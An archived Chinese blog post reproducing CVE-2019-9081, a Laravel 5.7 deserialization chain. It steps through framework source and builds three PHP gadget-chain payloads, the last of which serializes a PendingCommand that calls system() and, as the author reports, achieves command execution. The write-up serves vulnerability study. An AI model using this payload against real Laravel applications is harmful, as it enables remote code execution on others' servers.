---
title: Laravel_5.7.* 反序列化复现
author: yring
blog_name: yring
blog_url: https://yring-me.com/
source_url: https://yring-me.com/2023/10/07/Laravel
published_at: '2023-10-06'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- Web
- unserialize
- cve
summary: CVE-2019-9081 复现
license: 版权归原作者所有
content_hash: sha256:52392cff1643df200112762764db11e28e218ea05f513acec62136118258b0aa
---

> **原文标题**：Laravel_5.7.* 反序列化复现
> **作者 / 博客**：yring（[yring](https://yring-me.com/)）
> **原文链接**：<https://yring-me.com/2023/10/07/Laravel>
> **发布日期**：2023-10-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

CVE-2019-9081 复现

# 反序列化链分析

## 1. 入口

此反序列化漏洞入口位于 Illuminate\Foundation\Testing\PendingCommand destruct() 方法

```php
public function __destruct()
 {
     if ($this->hasExecuted) {
         return;
     }
     $this->run();
 }
```

分析：`$this->hasExecuted`默认为false不执行，所以会直接执行 `$this->run()`方法，查阅`run()`方法

```php
public function run()
   {
       $this->hasExecuted = true;

       $this->mockConsoleOutput();

       try {
           $exitCode = $this->app[Kernel::class]->call($this->command, $this->parameters);
       } catch (NoMatchingExpectationException $e) {
           if ($e->getMethodName() === 'askQuestion') {
               $this->test->fail('Unexpected question "'.$e->getActualArguments()[0]->getQuestion().'" was asked.');
           }

           throw $e;
       }

       if ($this->expectedExitCode !== null) {
           $this->test->assertEquals(
               $this->expectedExitCode, $exitCode,
               "Expected status code {$this->expectedExitCode} but received {$exitCode}."
           );
       }

       return $exitCode;
   }
```

会先经历`mockConsoleOutput()`方法，查看该方法

```php
protected function mockConsoleOutput()
{
    $mock = Mockery::mock(OutputStyle::class.'[askQuestion]', [
        (new ArrayInput($this->parameters)), $this->createABufferedOutputMock(),
    ]);

    foreach ($this->test->expectedQuestions as $i => $question) {
        $mock->shouldReceive('askQuestion')
            ->once()
            ->ordered()
            ->with(Mockery::on(function ($argument) use ($question) {
                return $argument->getQuestion() == $question[0];
            }))
            ->andReturnUsing(function () use ($question, $i) {
                unset($this->test->expectedQuestions[$i]);

                return $question[1];
            });
    }

    $this->app->bind(OutputStyle::class, function () use ($mock) {
        return $mock;
    });
}
```

大体意思就是对`$thie->test`和`$this->app`成员进行初始化

简单写个脚本调试

```php
<?php
namespace Illuminate\Foundation\Testing{
    use Faker\DefaultGenerator;
    use  Illuminate\Container\Container;

    class PendingCommand{
        protected $app;
        protected $command;
        protected $parameters;
        public $test;

        public function __construct($command,$parameters)
        {
            $this->command = $command;
            $this->parameters = $parameters;
            $this->test = new DefaultGenerator();
            $this->app = new DefaultGenerator();
        }
    }
}

namespace Faker{
    class DefaultGenerator{
        protected $default;
        public function __construct(){
            $this->default = ['1'];//这里用数组是因为原调用出会有一个foreach遍历
        }
    }
}

namespace {
    use Illuminate\Foundation\Testing\PendingCommand;
    echo urlencode(serialize(new PendingCommand('system',['ls'])));
}
```

这里使用`Faker\DefaultGenerator\DefaultGenerator`来为`test` 和`app`赋值是因为这类的``` __call()``__get() ```方法都比较简单

```php
public function __get($attribute)
{
    return $this->default;
}
/**
 * @param string $method
 * @param array $attributes
 *
 * @return mixed
 */
public function __call($method, $attributes)
{
    return $this->default;
}
```

直接报错

![](./images/01.webp)

问题出在这一句`$exitCode = $this->app[Kernel::class]->call($this->command, $this->parameters);`

也就是之前我们对`app`的赋值有问题，这里会把`app`当做一个数组来执行，返回去查看app的说明

```php
/**
 * The application instance.
 *
 * @var \Illuminate\Foundation\Application
 */
protected $app;
```

也就是说，`$app`是 `\Illuminate\Foundation\Application`的实例，修改一下Payload

```php
<?php

namespace Illuminate\Foundation\Testing{
    use Faker\DefaultGenerator;
    use Illuminate\Foundation\Application;

    class PendingCommand{
        protected $app;
        protected $command;
        protected $parameters;
        public $test;

        public function __construct($command,$parameters)
        {
            $this->command = $command;
            $this->parameters = $parameters;
            $this->test = new DefaultGenerator();
            $this->app = new Application();
        }
    }
}
namespace  Illuminate\Foundation{
    class Application{

    }
}

namespace Faker{
    class DefaultGenerator{
        protected $default;
        public function __construct(){
            $this->default = ['1'];//这里用数组是因为原调用出会有一个foreach遍历
        }
    }
}

namespace {
    use Illuminate\Foundation\Testing\PendingCommand;
    echo urlencode(serialize(new PendingCommand('system',['ls'])));
}
```

但是继续报错

![](./images/02.webp)

提示`Target [Illuminate\Contracts\Console\Kernel] is not instantiable`,也就是说`[Illuminate\Contracts\Console\Kernel]`这个东西对应的类无法被实例化。

那么我们单步调试看看

最终在`Illuminate\Container\Container.php`的`if ($this->isBuildable($concrete, $abstract))`方法报错

相关代码如下

```php
 $concrete = $this->getConcrete($abstract);

if ($this->isBuildable($concrete, $abstract)) {
  $object = $this->build($concrete);
}
else {
	$object = $this->make($concrete);
}
```

这里的`$abstract`就是`Illuminate\Contracts\Console\Kernel`这个字符串，也就是最前面的`Kernel::class`所对应的字符串

来看看这几个方法

```php
protected function getConcrete($abstract)
{
    if (! is_null($concrete = $this->getContextualConcrete($abstract))) {
        return $concrete;
    }
    // If we don't have a registered resolver or concrete for the type, we'll just
    // assume each type is a concrete name and will attempt to resolve it as is
    // since the container should be able to resolve concretes automatically.
    if (isset($this->bindings[$abstract])) {
        return $this->bindings[$abstract]['concrete'];
    }

    return $abstract;
}

protected function isBuildable($concrete, $abstract)
{
    return $concrete === $abstract || $concrete instanceof Closure;
}

public function build($concrete)
{
    if ($concrete instanceof Closure) {
        return $concrete($this, $this->getLastParameterOverride());
    }

    $reflector = new ReflectionClass($concrete);

    if (! $reflector->isInstantiable()) {
        return $this->notInstantiable($concrete);
    }

    $this->buildStack[] = $concrete;

    $constructor = $reflector->getConstructor();

    if (is_null($constructor)) {
        array_pop($this->buildStack);

        return new $concrete;
    }

    $dependencies = $constructor->getParameters();
    $instances = $this->resolveDependencies(
        $dependencies
    );

    array_pop($this->buildStack);

    return $reflector->newInstanceArgs($instances);
}
```

到这里其实就已经了然了。

字符串`Illuminate\Contracts\Console\Kernel`作为`$this->bindings`的键值，去取另一个数组，并从另一个数组中以键值`concrete`取出一个对象，否则就返回`Illuminate\Contracts\Console\Kernel`，然后去`build`一个对象，但是我们之前给`app`传入的对象显然不能实例化，因为我们之前没有对`bindings`赋值，传进去的`concrete`是字符串`Illuminate\Contracts\Console\Kernel`

所以我们就得为`app`的值构造一下。

先来看看我们需要什么，我们需要`app`是一个二维数组，[`Illuminate\Contracts\Console\Kernel`] => [`concrete` => 一个可以实例化的类]，并且这个类还得有call方法，因为最终返回的就是一个该类的实例化对象，然后调用这个对象的`call`方法

最后发现就是

`Illuminate\Container`下的`Container`类好用，不仅有`bindings`属性，还有`call`方法

于是再修改payload

```php
<?php

namespace Illuminate\Foundation\Testing{
    use Faker\DefaultGenerator;
    use  Illuminate\Container\Container;

    class PendingCommand{
        protected $app;
        protected $command;
        protected $parameters;
        public $test;

        public function __construct($command,$parameters)
        {
            $this->command = $command;
            $this->parameters = $parameters;
            $this->test = new DefaultGenerator();
            $this->app = new Container();
        }
    }
}

namespace Faker{
    class DefaultGenerator{
        protected $default;
        public function __construct(){
            $this->default = ['1'];
        }
    }
}

namespace Illuminate\Container{
    class Container{
        protected $bindings;
        public function __construct(){
            $this->bindings = ['Illuminate\Contracts\Console\Kernel' => ['concrete' => 'Illuminate\Container\\Container']];
        }
    }
}

namespace {

    use Illuminate\Foundation\Testing\PendingCommand;

    echo urlencode(serialize(new PendingCommand('system',['ls'])));
}
```

然后就可以成功打通

## 2.后记

1.判断哪里有问题就看程序在哪里crush掉，也就是类似于进入`catch`块

```php
return function ($passable) use ($destination) {
    try {
        return $destination($passable);
    } catch (Exception $e) {
        return $this->handleException($passable, $e);
    } catch (Throwable $e) {
        return $this->handleException($passable, new FatalThrowableError($e));
    }
};
```

2.动态调试还是比较重要的，不需要理解每一步具体是在干什么，但通过注释，变量名字大体都可以猜到是在干什么

3.一步一步复现成功，还是很开心哒！
